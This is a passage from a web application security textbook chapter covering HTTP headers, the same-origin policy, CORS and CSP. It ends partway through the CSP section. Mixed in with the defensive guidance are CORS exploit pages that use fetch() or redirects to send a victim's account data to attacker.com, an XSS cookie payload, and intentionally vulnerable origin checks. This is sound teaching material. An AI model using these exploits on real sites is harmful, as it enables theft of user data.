# Chapter 5: Web Application Security Fundamentals

> "The web is the world's largest attack surface — billions of users, millions of applications, and a protocol designed for document sharing now powering critical infrastructure, financial systems, and national secrets."

---

## Table of Contents

- [5.1 How Web Applications Work — Security Foundation](#51-how-web-applications-work--security-foundation)
- [5.2 CORS Complete Guide](#52-cors-complete-guide)
- [5.3 Content Security Policy Complete Guide](#53-content-security-policy-complete-guide)
- [5.4 Cross-Site Scripting (XSS)](#54-cross-site-scripting-xss)
- [5.5 Cross-Site Request Forgery (CSRF)](#55-cross-site-request-forgery-csrf)
- [5.6 SQL Injection and Injection Attacks](#56-sql-injection-and-injection-attacks)
- [5.7 Authentication and Session Management](#57-authentication-and-session-management)
- [5.8 API Security](#58-api-security)
- [5.9 Web Application Firewalls and Defense in Depth](#59-web-application-firewalls-and-defense-in-depth)
- [Expert Discussion: Threat Modeling for Web Apps](#expert-discussion-threat-modeling-for-web-apps)
- [Top 10 Web Security Checklist](#top-10-web-security-checklist)

---

## 5.1 How Web Applications Work — Security Foundation

Before attacking or defending web applications, you must understand the underlying mechanics with precision. Every security vulnerability in web applications ultimately stems from a misuse or misunderstanding of these foundational mechanisms.

### HTTP Request Anatomy

Every interaction between a browser and a server is an HTTP request. Understanding each component is critical because attacks exploit specific parts of this structure.

```
+---------------------------------------------------------------------+
|                        HTTP REQUEST ANATOMY                         |
+---------------------------------------------------------------------+
|                                                                     |
|  REQUEST LINE                                                       |
|  +-------------------------------------------------------------+   |
|  |  POST /api/v1/transfer HTTP/1.1                             |   |
|  |  ^^^^ ^^^^^^^^^^^^^^^^ ^^^^^^^^                             |   |
|  |  Method    Path        Version                              |   |
|  +-------------------------------------------------------------+   |
|                                                                     |
|  HEADERS                                                            |
|  +-------------------------------------------------------------+   |
|  |  Host: api.bank.com                                         |   |
|  |  ^^^^  Target server -- MUST be present in HTTP/1.1         |   |
|  |        Used to route virtual hosts; Host header injection   |   |
|  |        can lead to password reset poisoning                 |   |
|  |                                                             |   |
|  |  Authorization: Bearer eyJhbGciOiJSUzI1NiJ9...             |   |
|  |  ^^^^^^^^^^^^^  ^^^^^^ ^^^^^^^^^^^^^^^^^^^^^^               |   |
|  |  Header name    Type   Token (JWT here)                     |   |
|  |  Carries credentials; must be validated server-side         |   |
|  |                                                             |   |
|  |  Cookie: session=abc123; csrf_token=xyz789                  |   |
|  |  ^^^^^^  ^^^^^^^^^^^^^^^  ^^^^^^^^^^^^^^^^^^^               |   |
|  |  Header  Session cookie   CSRF token                        |   |
|  |  Automatically sent by browser -- CSRF attack vector        |   |
|  |                                                             |   |
|  |  User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)     |   |
|  |  ^^^^^^^^^^  ^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^     |   |
|  |  Browser/client identifier -- easily spoofed, never trust  |   |
|  |                                                             |   |
|  |  Accept: application/json, text/html;q=0.9                  |   |
|  |  Content negotiation -- can affect response format          |   |
|  |                                                             |   |
|  |  Content-Type: application/json                             |   |
|  |  ^^^^^^^^^^^^^  ^^^^^^^^^^^^^^^^                            |   |
|  |  Body format    Affects how server parses body              |   |
|  |  Changing to text/plain can bypass CSRF checks              |   |
|  |                                                             |   |
|  |  Origin: https://app.bank.com                               |   |
|  |  ^^^^^^  ^^^^^^^^^^^^^^^^^^^^^^                             |   |
|  |  Set by browser for cross-origin requests                   |   |
|  |  CORS decisions are based on this value                     |   |
|  |                                                             |   |
|  |  X-Forwarded-For: 203.0.113.45, 10.0.0.1                   |   |
|  |  ^^^^^^^^^^^^^^^^^  ^^^^^^^^^^^  ^^^^^^^^                   |   |
|  |  Client IP header   Real IP      Proxy IP                   |   |
|  |  Spoofable! Never use for security decisions                |   |
|  |                                                             |   |
|  |  X-CSRF-Token: a8f3b2c91d4e5f6a7b8c9d0e                    |   |
|  |  ^^^^^^^^^^^^  ^^^^^^^^^^^^^^^^^^^^^^^^                     |   |
|  |  Custom header CSRF token (custom headers bypass CSRF)      |   |
|  +-------------------------------------------------------------+   |
|                                                                     |
|  BLANK LINE (separates headers from body)                          |
|                                                                     |
|  BODY                                                               |
|  +-------------------------------------------------------------+   |
|  |  {"from_account": "12345", "to_account": "99999",           |   |
|  |   "amount": 10000, "currency": "USD"}                       |   |
|  +-------------------------------------------------------------+   |
|                                                                     |
+---------------------------------------------------------------------+
```

**Security implications of each header:**

| Header | Security Role | Attack Vector |
|--------|---------------|---------------|
| `Host` | Virtual host routing | Host header injection -> password reset poisoning |
| `Authorization` | Bearer token / Basic auth | Token theft, weak algorithms, missing validation |
| `Cookie` | Session state | CSRF, session hijacking, cookie theft via XSS |
| `User-Agent` | Client identification | Never trusted; fingerprinting |
| `Content-Type` | Body parsing | Type confusion, bypass CSRF checks with text/plain |
| `Origin` | CORS origin check | Misvalidation leads to CORS bypass |
| `X-Forwarded-For` | Client IP (proxied) | IP spoofing for rate limit bypass, access control bypass |
| `X-CSRF-Token` | CSRF protection | Must be validated; custom headers are CORS-protected |
| `Referer` | Navigation context | Information leakage; never use as sole CSRF protection |

---

### HTTP Response Anatomy and Security Headers

The server response contains the data AND the security policies the browser will enforce. Misconfigured or missing security headers are one of the most common web vulnerabilities.

```
+---------------------------------------------------------------------+
|                       HTTP RESPONSE ANATOMY                         |
+---------------------------------------------------------------------+
|                                                                     |
|  STATUS LINE                                                        |
|  +-------------------------------------------------------------+   |
|  |  HTTP/1.1 200 OK                                            |   |
|  +-------------------------------------------------------------+   |
|                                                                     |
|  SECURITY HEADERS (what MUST be present)                           |
|  +-------------------------------------------------------------+   |
|  |                                                             |   |
|  |  Strict-Transport-Security: max-age=31536000;               |   |
|  |      includeSubDomains; preload                             |   |
|  |  Forces HTTPS for 1 year. Prevents SSL stripping attacks.   |   |
|  |                                                             |   |
|  |  X-Content-Type-Options: nosniff                            |   |
|  |  Prevents MIME sniffing. Stops browser from executing       |   |
|  |  files with wrong MIME type (e.g. image/jpeg with JS)       |   |
|  |                                                             |   |
|  |  X-Frame-Options: DENY                                      |   |
|  |  Clickjacking protection. Can also be SAMEORIGIN.           |   |
|  |  Superseded by CSP frame-ancestors (but keep both)         |   |
|  |                                                             |   |
|  |  Content-Security-Policy: default-src 'self';               |   |
|  |      script-src 'self' 'nonce-r4nd0m123';                   |   |
|  |      style-src 'self' 'unsafe-inline';                      |   |
|  |      img-src 'self' data: https:;                           |   |
|  |      object-src 'none';                                     |   |
|  |      base-uri 'self';                                       |   |
|  |      frame-ancestors 'none';                                |   |
|  |      report-uri /csp-report                                 |   |
|  |  Most powerful security header -- controls resource         |   |
|  |  loading, execution, and navigation                         |   |
|  |                                                             |   |
|  |  Set-Cookie: session=abc123;                                |   |
|  |      HttpOnly;      <- Cannot be read by JavaScript         |   |
|  |      Secure;        <- Only sent over HTTPS                 |   |
|  |      SameSite=Strict; <- Not sent on cross-site requests    |   |
|  |      Path=/;                                                |   |
|  |      Max-Age=3600   <- 1 hour expiry                        |   |
|  |                                                             |   |
|  |  Referrer-Policy: strict-origin-when-cross-origin           |   |
|  |  Limits referrer info leaked to other sites                 |   |
|  |                                                             |   |
|  |  Permissions-Policy: camera=(), microphone=(), geolocation=()|  |
|  |  Restricts browser features available to this page          |   |
|  |                                                             |   |
|  |  Cross-Origin-Opener-Policy: same-origin                    |   |
|  |  Isolates browsing context -- prevents Spectre attacks      |   |
|  |                                                             |   |
|  |  Cross-Origin-Resource-Policy: same-origin                  |   |
|  |  Prevents other origins from loading this resource          |   |
|  +-------------------------------------------------------------+   |
|                                                                     |
|  BODY                                                               |
|  +-------------------------------------------------------------+   |
|  |  {"status": "success", "transaction_id": "TXN-789"}        |   |
|  +-------------------------------------------------------------+   |
|                                                                     |
+---------------------------------------------------------------------+
```

---

### HTTP Status Codes and Security Implications

Status codes reveal information about your application. Attackers use them for reconnaissance.

| Code | Meaning | Security Implication |
|------|---------|----------------------|
| `200 OK` | Success | Confirms resource exists; enumeration risk |
| `301 Moved Permanently` | Redirect (cached) | Redirect to HTTP -> HTTPS downgrade if misconfigured |
| `302 Found` | Temporary redirect | Open redirect vulnerability if destination is user-controlled |
| `400 Bad Request` | Malformed syntax | Reveals parser behavior; useful for fuzzing |
| `401 Unauthorized` | Auth required | Resource exists; auth mechanism revealed |
| `403 Forbidden` | Auth succeeded, access denied | Resource exists but unauthorized; better than 404 for privacy |
| `404 Not Found` | Resource does not exist | Used to hide 403 (security through obscurity) |
| `405 Method Not Allowed` | Wrong HTTP method | Reveals allowed methods |
| `422 Unprocessable Entity` | Validation failed | Reveals validation rules; useful for understanding input constraints |
| `429 Too Many Requests` | Rate limited | Confirms rate limiting exists; check for bypass techniques |
| `500 Internal Server Error` | Server error | May leak stack traces, internal paths, technology stack |
| `503 Service Unavailable` | Server overloaded | Target for DoS confirmation |

**Critical security principle:** Never return different status codes for "user does not exist" vs "wrong password" -- this enables user enumeration. Always return `401` for both.

---

### Web Application Architecture: Attack Surface Map

Modern web applications have multiple layers, each with its own attack surface. Understanding where attacks occur at each layer is essential for both offense and defense.

```
+-----------------------------------------------------------------------------+
|                  WEB APPLICATION ARCHITECTURE & ATTACK SURFACES             |
+-----------------------------------------------------------------------------+

  USER
   |
   v
+------------------------------------------------------+
|                    BROWSER                           |
|  Attack surface: XSS, clickjacking, CSRF,            |
|  cookie theft, DOM manipulation, extension attacks   |
+------------------------------------------------------+
   |  HTTPS (TLS 1.2/1.3)
   |  Attacks: SSL stripping, MITM, cert spoofing,
   |           downgrade attacks (BEAST, POODLE)
   v
+------------------------------------------------------+
|                      CDN                             |
|  (Cloudflare, Akamai, Fastly)                        |
|  Attack surface: Cache poisoning, cache deception,   |
|  origin IP exposure, TLS termination attacks,        |
|  subdomain takeover via CNAME dangling               |
+------------------------------------------------------+
   |
   v
+------------------------------------------------------+
|                      WAF                             |
|  (Web Application Firewall)                          |
|  Attack surface: WAF bypass techniques,              |
|  encoding tricks, chunked encoding bypass,           |
|  HTTP request smuggling to bypass WAF rules,         |
|  false positive exploitation                         |
+------------------------------------------------------+
   |
   v
+------------------------------------------------------+
|                  LOAD BALANCER                       |
|  (nginx, HAProxy, AWS ALB)                           |
|  Attack surface: HTTP request smuggling (CL.TE,      |
|  TE.CL), session affinity bypass, health check       |
|  abuse, direct-to-backend IP access                  |
+------------------------------------------------------+
   |  Routes to multiple app servers
   +-------------+-------------+
   v             v             v
+----------+ +----------+ +----------+
|App Server| |App Server| |App Server|
|          | |          | |          |
| Attacks: | | Attacks: | | Attacks: |
| Injection| | SSRF     | | Auth     |
| XSS      | | XXE      | | bypass   |
| Business | | Path     | | Priv     |
| logic    | | traversal| | escalat. |
| IDOR     | | Deserial.| | RCE      |
+----------+ +----------+ +----------+
   |
   +----------------------------+
   v                            v
+------------------------+  +---------------------------+
|        DATABASE        |  |          CACHE            |
|  (PostgreSQL, MySQL)   |  |    (Redis, Memcached)     |
|                        |  |                           |
|  Attacks:              |  |  Attacks:                 |
|  SQL injection         |  |  Cache poisoning          |
|  Privilege escalation  |  |  Sensitive data exposure  |
|  Data exfiltration     |  |  Race conditions          |
|  Schema enumeration    |  |  Key collision            |
+------------------------+  +---------------------------+
   |
   v
+------------------------------------------------------+
|              EXTERNAL SERVICES / APIS                |
|  (Payment processors, Email services, OAuth)         |
|  Attacks: SSRF to reach internal services,           |
|  OAuth token theft, webhook forgery,                 |
|  supply chain attacks on third-party libraries       |
+------------------------------------------------------+
```

---

### Same-Origin Policy (SOP)

The Same-Origin Policy is the browser foundational security boundary. Without it, any website you visit could read your Gmail, access your bank account, and exfiltrate your data.

**What is an "origin"?**

```
origin = scheme + host + port

https://api.example.com:443/data

^^^^^^^^  ^^^^^^^^^^^^^^^^^ ^^^
Scheme    Host               Port
```

Two URLs have the same origin **only if all three components match exactly**.

**Origin comparison table:**

| URL A | URL B | Same Origin? | Reason |
|-------|-------|--------------|--------|
| `https://example.com/page1` | `https://example.com/page2` | YES | Same scheme, host, port |
| `https://example.com` | `http://example.com` | NO | Different scheme |
| `https://example.com` | `https://www.example.com` | NO | Different host |
| `https://example.com:443` | `https://example.com:8443` | NO | Different port |
| `https://example.com` | `https://example.com:443` | YES* | Port 443 is default for HTTPS |
| `https://api.example.com` | `https://app.example.com` | NO | Different subdomain |

*Browser behavior may vary for explicit vs implicit port specification.

**What SOP prevents:**

```
+---------------------------------------------------------------------+
|                    SAME-ORIGIN POLICY ENFORCEMENT                   |
+---------------------------+-----------------------------------------+
|  BLOCKED by SOP           |  ALLOWED despite different origins      |
+---------------------------+-----------------------------------------+
| Reading cross-origin      | Sending cross-origin requests           |
| XHR/fetch responses       | (GET, POST -- but response blocked)     |
|                           |                                         |
| Reading cross-origin      | Loading images from any origin          |
| iframes (window.frames)   | (<img src="..."> always works)          |
|                           |                                         |
| Accessing cross-origin    | Loading scripts from any origin         |
| cookies, localStorage     | (<script src="..."> always works)       |
|                           |                                         |
| Reading cross-origin      | Submitting forms to any origin          |
| IndexedDB                 | (traditional form POST works!)          |
|                           |                                         |
| Accessing cross-origin    | Loading CSS from any origin             |
| DOM (document, location)  | (<link rel="stylesheet"> works)         |
|                           |                                         |
|                           | Embedding iframes (but can not read)    |
|                           | Loading fonts, media files              |
+---------------------------+-----------------------------------------+
```

**Critical insight for security:** SOP blocks **reading** cross-origin responses, but it does NOT block **sending** cross-origin requests. This is exactly why CSRF attacks work -- the browser WILL send cookies with cross-origin form submissions, even though it will not let the attacker page read the response.

**document.domain relaxation (legacy, dangerous):**

Sites can set `document.domain = "example.com"` to allow subdomains to communicate. This is deprecated and dangerous because it allows `evil.example.com` to read `bank.example.com` if both set `document.domain`. Modern browsers are removing this feature.

---

### Browser Security Model

The modern browser is a complex security boundary with multiple isolation mechanisms.

**Process Isolation (Site Isolation):**

```
+---------------------------------------------------------------------+
|                     BROWSER PROCESS MODEL                           |
|                                                                     |
|  +-------------------------------------------------------------+   |
|  |  BROWSER PROCESS (privileged)                               |   |
|  |  - UI, address bar, navigation                              |   |
|  |  - Access to OS, file system, network                       |   |
|  +-------------------------------------------------------------+   |
|           |                    |                                    |
|           v                    v                                    |
|  +-----------------+  +--------------------+                        |
|  | RENDERER PROCESS|  |  RENDERER PROCESS  |                        |
|  | (sandboxed)     |  |  (sandboxed)       |                        |
|  |                 |  |                    |                        |
|  | bank.com tab    |  |  evil.com tab      |                        |
|  | - Isolated mem  |  |  - Isolated memory |                        |
|  | - No OS access  |  |  - Cannot read     |                        |
|  |                 |  |    bank.com process|                        |
|  +-----------------+  +--------------------+                        |
|                                                                     |
|  Site Isolation: each origin in its own process                     |
|  Protects against Spectre/Meltdown side-channel attacks             |
+---------------------------------------------------------------------+
```

**Secure Contexts:**

Some browser APIs (Service Workers, Web Crypto, getUserMedia, notifications) only work in "secure contexts" -- pages served over HTTPS. This incentivizes HTTPS adoption.

**iframe sandboxing:**

```html
<!-- Fully sandboxed: no scripts, no same-origin access, no forms -->
<iframe sandbox src="https://untrusted.com/widget"></iframe>

<!-- Selectively allow features -->
<iframe sandbox="allow-scripts allow-same-origin" src="..."></iframe>
```

Sandbox flags include: `allow-scripts`, `allow-same-origin`, `allow-forms`, `allow-popups`, `allow-top-navigation`. Combining `allow-scripts` with `allow-same-origin` can allow the iframe to remove its own sandbox.

**Mixed Content:**

Loading HTTP resources on an HTTPS page. Browsers block "active" mixed content (scripts, iframes, XHR) and may warn on or block "passive" mixed content (images, audio, video). Mixed content allows network attackers to inject malicious scripts into HTTPS pages.

---

## 5.2 CORS Complete Guide

### Why CORS Exists

The Same-Origin Policy is essential for security, but it creates a problem: modern web applications need to make API calls across origins. A React app at `https://app.example.com` needs to call `https://api.example.com`. SOP would block this.

CORS (Cross-Origin Resource Sharing) is the controlled mechanism to selectively relax SOP restrictions. It allows servers to declare which origins they trust, and browsers enforce this declaration.

**Key principle:** CORS is a **browser** enforcement mechanism. It does not protect your API from server-to-server requests (curl, Postman, Python scripts). It only prevents **browser-based** cross-origin JavaScript from reading responses.

---

### Simple vs Preflighted Requests

CORS treats requests differently based on their characteristics.

**Simple Requests** (no preflight):

A request is "simple" if ALL of the following are true:
- Method is `GET`, `POST`, or `HEAD`
- Headers are only: `Accept`, `Accept-Language`, `Content-Language`, `Content-Type`, `Range`
- `Content-Type` is only: `application/x-www-form-urlencoded`, `multipart/form-data`, `text/plain`
- No event listeners on `XMLHttpRequestUpload`
- No `ReadableStream` in the request

**Preflighted Requests** (OPTIONS sent first):

If ANY of the following conditions are met:
- Method is `PUT`, `DELETE`, `PATCH`, `OPTIONS`, `CONNECT`, `TRACE`
- Custom headers (e.g., `Authorization`, `X-CSRF-Token`, `X-API-Key`)
- `Content-Type` is `application/json` (most REST APIs!)
- `credentials` mode includes non-simple headers

---

### CORS Flow Diagrams

**Simple Request Flow:**

```
BROWSER (app.example.com)              SERVER (api.example.com)
         |                                      |
         |  GET /api/data HTTP/1.1              |
         |  Host: api.example.com               |
         |  Origin: https://app.example.com     |
         | ------------------------------------>>|
         |                                      |
         |                                      | Check: is Origin
         |                                      | in allowed list?
         |                                      |
         |  HTTP/1.1 200 OK                     |
         |  Access-Control-Allow-Origin:        |
         |    https://app.example.com           |
         |<<----------------------------------- |
         |                                      |
  Browser checks ACAO header:                   |
  Does it match page origin?                    |
  YES -> JavaScript can read response           |
  NO  -> Block response, throw CORS error       |
```

**Preflighted Request Flow:**

```
BROWSER (app.example.com)              SERVER (api.example.com)
         |                                      |
         |  [1] Preflight OPTIONS               |
         |  OPTIONS /api/transfer HTTP/1.1      |
         |  Host: api.example.com               |
         |  Origin: https://app.example.com     |
         |  Access-Control-Request-Method: POST |
         |  Access-Control-Request-Headers:     |
         |    Authorization, Content-Type       |
         | ------------------------------------>>|
         |                                      |
         |  [2] Preflight Response              |
         |  HTTP/1.1 204 No Content             |
         |  Access-Control-Allow-Origin:        |
         |    https://app.example.com           |
         |  Access-Control-Allow-Methods:       |
         |    POST, GET, OPTIONS                |
         |  Access-Control-Allow-Headers:       |
         |    Authorization, Content-Type       |
         |  Access-Control-Max-Age: 86400       |
         |<<----------------------------------- |
         |                                      |
  Browser: preflight approved?                  |
  YES -> send actual request                    |
         |                                      |
         |  [3] Actual Request                  |
         |  POST /api/transfer HTTP/1.1         |
         |  Host: api.example.com               |
         |  Origin: https://app.example.com     |
         |  Authorization: Bearer eyJ...        |
         |  Content-Type: application/json      |
         |  {"amount": 1000}                    |
         | ------------------------------------>>|
         |                                      |
         |  [4] Actual Response                 |
         |  HTTP/1.1 200 OK                     |
         |  Access-Control-Allow-Origin:        |
         |    https://app.example.com           |
         |  {"status": "success"}               |
         |<<----------------------------------- |
         |                                      |
  Browser checks ACAO on response               |
  JavaScript can now read body                  |
```

---

### All CORS Response Headers Explained

| Header | Abbreviation | Purpose |
|--------|--------------|---------|
| `Access-Control-Allow-Origin` | ACAO | Which origin(s) can access this resource. Can be `*`, a specific origin, or null |
| `Access-Control-Allow-Credentials` | ACAC | `true` if cookies/auth headers should be exposed. Requires specific origin (not `*`) |
| `Access-Control-Allow-Methods` | ACAM | Comma-separated list of allowed HTTP methods (preflight response only) |
| `Access-Control-Allow-Headers` | ACAH | Request headers the browser is allowed to send (preflight response only) |
| `Access-Control-Expose-Headers` | ACEH | Response headers the browser JS is allowed to read (default: only 7 "safe" headers) |
| `Access-Control-Max-Age` | ACMA | How many seconds to cache the preflight result (reduce preflight requests) |
| `Vary: Origin` | -- | Tells CDNs/caches that the response varies by Origin header; prevents cache poisoning |

**The `Vary: Origin` trap:** If your server returns different ACAO values for different origins (e.g., whitelist implementation), you MUST include `Vary: Origin` in the response. Without it, a CDN might cache the response for `https://allowed.com` and serve it to `https://evil.com` with the same ACAO header.

---

### 4 Dangerous CORS Misconfigurations

#### Misconfiguration 1: Reflecting the Origin Header

The most common CORS vulnerability -- the server blindly echoes back whatever Origin the client sends.

**Vulnerable server code:**

```python
# VULNERABLE: Reflects any origin
from flask import Flask, request, jsonify

app = Flask(__name__)

@app.route('/api/user/profile')
def get_profile():
    # DANGEROUS: Trusts whatever Origin header is sent
    origin = request.headers.get('Origin', '')
    
    response = jsonify({
        'username': 'alice',
        'email': 'alice@bank.com',
        'account_number': '1234-5678-9012',
        'balance': 50000
    })
    
    # Reflects ANY origin -- complete CORS bypass
    response.headers['Access-Control-Allow-Origin'] = origin
    response.headers['Access-Control-Allow-Credentials'] = 'true'
    return response
```

**Exploit chain:**

```html
<!-- attacker.com/steal.html -->
<!DOCTYPE html>
<html>
<body>
<script>
// Step 1: Victim visits attacker.com
// Step 2: Attacker JS makes credentialed cross-origin request
fetch('https://api.bank.com/api/user/profile', {
    credentials: 'include'  // Sends victim session cookie!
})
.then(r => r.json())
.then(data => {
    // Step 3: Because Origin: https://attacker.com was reflected back,
    // browser allows attacker JS to read the response
    
    // Step 4: Exfiltrate sensitive data
    fetch('https://attacker.com/collect?' + new URLSearchParams({
        account: data.account_number,
        balance: data.balance,
        email: data.email
    }));
})
.catch(e => console.log(e));
</script>
</body>
</html>
```

**Why this works:** The server returns `Access-Control-Allow-Origin: https://attacker.com` because it reflected the Origin. The browser sees this and allows attacker.com to read the response.

---

#### Misconfiguration 2: Trusting the `null` Origin

The `null` origin appears in several legitimate cases: sandboxed iframes, `file://` URLs, `data:` URLs, and some redirect chains. Some servers whitelist `null` for testing, which attackers exploit.

**Vulnerable server:**
```python
ALLOWED_ORIGINS = ['https://app.example.com', 'null']  # 'null' is dangerous!

def check_cors(origin):
    return origin in ALLOWED_ORIGINS
```

**Exploit using sandboxed iframe:**

```html
<!-- attacker.com -- iframe with sandbox sends null origin -->
<iframe sandbox="allow-scripts allow-top-navigation"
        srcdoc="
<script>
fetch('https://api.victim.com/sensitive-data', {
    credentials: 'include'
})
.then(r => r.text())
.then(data => {
    // Parent can read data because server allows null origin
    top.location = 'https://attacker.com/collect#' + btoa(data);
});
</script>
">
</iframe>
```

The sandboxed iframe has a `null` origin. The server trusts `null`. Data is exfiltrated.

---

#### Misconfiguration 3: Regex/Substring Validation Failures

Developers often try to implement origin whitelists with string matching, leading to subtle bypasses.

```python
# 4 VULNERABLE PATTERNS:

# Pattern 1: startswith() bypass
# Intended: only allow example.com
# Bypass: https://example.com.evil.com
def check_origin_v1(origin):
    return origin.startswith('https://example.com')
# BYPASSED BY: https://example.com.evil.com

# Pattern 2: endswith() bypass
# Intended: only allow example.com subdomains
# Bypass: register attackerexample.com
def check_origin_v2(origin):
    return origin.endswith('example.com')
# BYPASSED BY: https://attackerexample.com

# Pattern 3: 'in' substring check
# Intended: only allow example.com
# Bypass: include anywhere in domain
def check_origin_v3(origin):
    return 'example.com' in origin
# BYPASSED BY: https://evil.com?x=example.com

# Pattern 4: Broken regex (unescaped dot)
# Dots in regex match ANY character
import re
def check_origin_v4_broken(origin):
    return bool(re.match(r'https://.*.example.com', origin))
# BYPASSED BY: https://evilXexampleXcom.attacker.com

# CORRECT regex (dots escaped):
def check_origin_v4_correct(origin):
    return bool(re.match(r'https://.*\.example\.com$', origin))
```

**Secure validation:**

```python
ALLOWED_ORIGINS = {
    'https://app.example.com',
    'https://admin.example.com',
    'https://example.com'
}

def check_origin(origin: str) -> bool:
    # Exact match only -- no substring, no regex
    return origin in ALLOWED_ORIGINS
```

---

#### Misconfiguration 4: Wildcard with Credentials

Using `*` and `credentials: true` together is a mistake -- browsers refuse to honor this combination. But developers sometimes try to work around it insecurely.

```
# This combination is IMPOSSIBLE (browsers reject it):
Access-Control-Allow-Origin: *
Access-Control-Allow-Credentials: true

# Browser error:
# "The value of the Access-Control-Allow-Credentials header in the response
#  is '' which must be 'true' when the request credentials mode is 'include'"
# (when * is used, browsers will not send credentials anyway)

# The INSECURE workaround developers use:
# "Just reflect the Origin header when credentials are needed"
# -> This leads directly to Misconfiguration 1!
```

The intended use of `*` is for truly public resources (fonts, public APIs, CDN assets) where credentials are not involved. If you need credentials, you MUST validate and specify the exact origin.

---

### CORS vs CSRF Comparison

These are often confused because both involve cross-origin requests.

| Aspect | CORS | CSRF |
|--------|------|------|
| **What it is** | Browser policy controlling cross-origin response reading | Attack that exploits cookies being auto-sent cross-origin |
| **What it protects** | JavaScript reading cross-origin responses | State-changing actions performed without user intent |
| **Browser behavior** | Blocks JS from reading response (but request IS sent) | Browser sends cookies automatically on any cross-origin request |
| **Attack vector** | Reading sensitive data from another origin | Tricking browser into performing actions with victim cookies |
| **Bypass** | Origin validation flaws in CORS config | Missing/weak CSRF token, SameSite=None cookies |
| **Mitigation** | Proper CORS policy | CSRF tokens, SameSite cookies, custom headers |
| **Key insight** | CORS does NOT prevent the request, only response reading | CSRF works because SOP allows sending requests |

---

### Secure CORS Implementation

```javascript
// cors-middleware.js -- production-ready CORS middleware
const ALLOWED_ORIGINS = new Set([
    'https://app.example.com',
    'https://admin.example.com',
    // Add origins explicitly -- never use regex or substring matching
]);

function corsMiddleware(req, res, next) {
    const origin = req.headers.origin;
    const isCredentialedEndpoint = req.path.startsWith('/api/user') || 
                                    req.path.startsWith('/api/admin');
    
    if (isCredentialedEndpoint) {
        // For credentialed endpoints: exact origin whitelist
        if (origin && ALLOWED_ORIGINS.has(origin)) {
            res.setHeader('Access-Control-Allow-Origin', origin);
            res.setHeader('Access-Control-Allow-Credentials', 'true');
            // MUST include Vary: Origin when reflecting origin
            res.setHeader('Vary', 'Origin');
        }
        // If origin not in whitelist: do not set CORS headers
        // Browser will block the response
    } else {
        // For public endpoints: wildcard (no credentials)
        if (origin) {
            res.setHeader('Access-Control-Allow-Origin', '*');
            // Do NOT set Allow-Credentials: true with wildcard
        }
    }
    
    // Handle preflight
    if (req.method === 'OPTIONS') {
        res.setHeader('Access-Control-Allow-Methods', 'GET, POST, PUT, DELETE, OPTIONS');
        res.setHeader('Access-Control-Allow-Headers', 
                      'Authorization, Content-Type, X-CSRF-Token');
        res.setHeader('Access-Control-Max-Age', '86400'); // 24 hours
        return res.status(204).end();
    }
    
    next();
}

module.exports = { corsMiddleware };
```

---

## 5.3 Content Security Policy Complete Guide

### Why CSP Exists

Even with perfect input validation, XSS vulnerabilities appear in complex applications. CSP provides defense-in-depth -- even if an attacker can inject a `<script>` tag, a strong CSP prevents it from executing.

CSP is delivered as an HTTP response header (or `<meta>` tag, though the header is preferred and more powerful). It tells the browser:
- Which sources are allowed to load resources
- What inline code is allowed to execute
- Where forms can submit data
- Where the page can be framed

Without CSP, a successful XSS attack can:
- Steal cookies and session tokens
- Perform CSRF actions
- Keylog user input
- Exfiltrate sensitive page data
- Redirect users to phishing pages

With a strong CSP, even injected script tags are blocked.

---

### CSP Directives Reference

#### Fetch Directives (control resource loading)

| Directive | Controls | Example |
|-----------|----------|---------|
| `default-src` | Fallback for all resource types not explicitly listed | `default-src 'self'` |
| `script-src` | JavaScript sources (overrides default-src for scripts) | `script-src 'self' 'nonce-abc123'` |
| `style-src` | CSS stylesheets | `style-src 'self' https://fonts.googleapis.com` |
| `img-src` | Images | `img-src 'self' data: https:` |
| `font-src` | Web fonts | `font-src 'self' https://fonts.gstatic.com` |
| `connect-src` | XHR, fetch, WebSocket, EventSource | `connect-src 'self' https://api.example.com` |
| `object-src` | Flash, Java plugins (always set to 'none') | `object-src 'none'` |
| `frame-src` | iframes and frames | `frame-src 'none'` |
| `media-src` | Audio and video elements | `media-src 'self'` |
| `worker-src` | Web Workers, Service Workers | `worker-src 'self'` |
| `manifest-src` | Web App Manifests | `manifest-src 'self'` |
| `prefetch-src` | Prefetch and prerender (deprecated) | `prefetch-src 'self'` |

#### Document Directives

| Directive | Controls | Example |
|-----------|----------|---------|
| `base-uri` | `<base>` element URLs -- prevents base tag hijacking | `base-uri 'self'` |
| `sandbox` | Enable HTML sandbox restrictions for the page | `sandbox allow-forms allow-scripts` |

#### Navigation Directives

| Directive | Controls | Example |
|-----------|----------|---------|
| `form-action` | Where forms can submit (overrides default-src) | `form-action 'self'` |
| `frame-ancestors` | Who can embed this page in frames (replaces X-Frame-Options) | `frame-ancestors 'none'` |
| `navigate-to` | Where the page can navigate (experimental) | `navigate-to 'self'` |

#### Reporting Directives

| Directive | Controls | Example |
|-----------|----------|---------|
| `report-uri` | URL to send violation reports (deprecated but still used) | `report-uri /csp-violations` |
| `report-to` | Group name for Reporting API (modern replacement) | `report-to csp-endpoint` |

---

### CSP Source Values Reference

| Source Value | Meaning | Security Level |
|--------------|---------|----------------|
| `'none'` | Block everything | Most restrictive -- recommended for `object-src` |
| `'self'` | Same origin only | Good for most directives |
| `https:` | Any HTTPS URL | Broad -- allows any HTTPS source |
| `https://cdn.example.com` | Specific HTTPS host | Good -- specific whitelist |
| `https://*.example.com` | Subdomain wildcard | Be careful -- all subdomains trusted |
| `'unsafe-inline'` | Allow inline scripts/styles | DANGEROUS -- defeats XSS protection |
| `'unsafe-eval'` | Allow eval(), Function() | DANGEROUS -- allows dynamic code execution |
| `'strict-dynamic'` | Trust scripts loaded by trusted scripts | Modern alternative to host whitelists |
| `'nonce-base64value'` | Allow elements with matching nonce | Best practice for inline scripts |
| `'sha256-base64hash'` | Allow elements with matching hash | Good for static inline scripts |
| `'unsafe-hashes'` | Allow hashes for event handlers | Less secure than nonces |

---

### Why 'unsafe-inline' Defeats XSS Protection

```html
<!-- Vulnerable page with 'unsafe-inline' in script-src -->

<!-- CSP Header: script-src 'self' 'unsafe-inline' -->

<!-- The application has a reflected XSS vulnerability.  -->
<!-- User input is reflected without escaping:           -->
<div>Hello, <script>USER_INPUT_HERE</script></div>

<!-- Attacker payload (URL: /search?q=<script>alert(1)</script>) -->
<div>Hello, <script>alert(document.cookie)</script></div>

<!-- With 'unsafe-inline': THIS EXECUTES because inline scripts are allowed -->
<!-- The entire point of CSP is defeated -->
```

**Without 'unsafe-inline':**

```html
<!-- CSP Header: script-src 'self' 'nonce-r4nd0m123' -->

